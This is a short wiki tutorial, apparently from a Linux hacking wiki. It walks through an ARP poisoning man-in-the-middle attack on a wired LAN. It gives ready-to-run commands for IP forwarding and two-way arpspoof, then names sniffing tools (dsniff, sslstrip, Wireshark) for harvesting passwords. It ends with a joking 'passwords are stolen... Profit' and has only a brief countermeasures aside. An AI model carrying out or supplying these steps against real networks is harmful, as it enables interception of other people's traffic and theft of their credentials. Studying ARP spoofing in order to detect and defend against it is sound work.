This guide is a basic walk-through on how to perform an ARP poisoning attack against a wired LAN.

### Kill Chain

1. Reconnaissance: determine IPv4 addresses ([nmap](https://github.com/jennydaman/twlinux/wiki/nmap))
2. Attack: **man in the middle (MitM)**
3. Compromise: [network analysis utility](#step-3-packet-sniffing)
4. Report: avoid untrusted/unencrypted connections.
<details><summary>Countermeasures</summary>
Dynamic ARP inspection (DAI) can detect ARP poisoning on enterprise-grade switches.

Users and administrators may also manually monitor changes to the ARP table.
</details>

## Step 1. IP forwarding

```sh
sysctl -w  net.ipv4.ip_forward=1
```

Or:

```sh
echo 1 > /proc/sys/net/ipv4/ip_forward
```

## Step 2. ARP spoofing

`$server.ip` can be either

- the network *gateway*, if the client is attempting to connect to the Internet
- an *IP address*, if the server is on the client's LAN.

```sh
arpspoof -i eth0 -t $client.ip $server.ip
arpspoof -i eth0 -t $server.ip $client.ip
```

- `-t` specifies the target. See `man arpspoof`.
- `-i` specifies the interface. The command `ip addr show` lists the available network interfaces.

Optionally, append ` & > /dev/null` to run the jobs in the background and suppress output.

<details><summary>Clear ARP cache on a Linux client</summary>
<pre>ip -s -s neigh flush all</pre>
</details>

## Step 3. Packet sniffing

Choose a network analysis utility.

- **dsniff**
<details><summary>high level password sniffing</summary>
From Wikipedia: 

<blockquote>[dsniff] handles FTP, Telnet, SMTP, HTTP, POP, poppass, NNTP, IMAP, SNMP, LDAP, Rlogin, RIP, OSPF, PPTP MS-CHAP, NFS, VRRP, YP/NIS, SOCKS, X11, CVS, IRC, AIM, ICQ, Napster, PostgreSQL, Meeting Maker, Citrix ICA, Symantec pc Anywhere, NAI Sniffer, Microsoft SMB, Oracle SQL*Net, Sybase[,] and Microsoft SQL protocols.</blockquote>
</details>
<br>

- [**sslstrip**](https://github.com/jennydaman/twlinux/wiki/sslstrip): could be used to hijack HTTP POST requests.
- **tcpdump**: low level network logging
- [**wireshark**](https://github.com/jennydaman/twlinux/wiki/Spying-on-HTTP-using-Wireshark): easy to use cross-platform GUI.

### Next steps

1. Wait for network activity
2. passwords are stolen
3. ????
4. Profit.

***** 

Sources

- https://null-byte.wonderhowto.com/how-to/hack-like-pro-conduct-simple-man-middle-attack-0147291/
- https://su2.info/doc/arpspoof.php
- https://en.wikipedia.org/wiki/DSniff
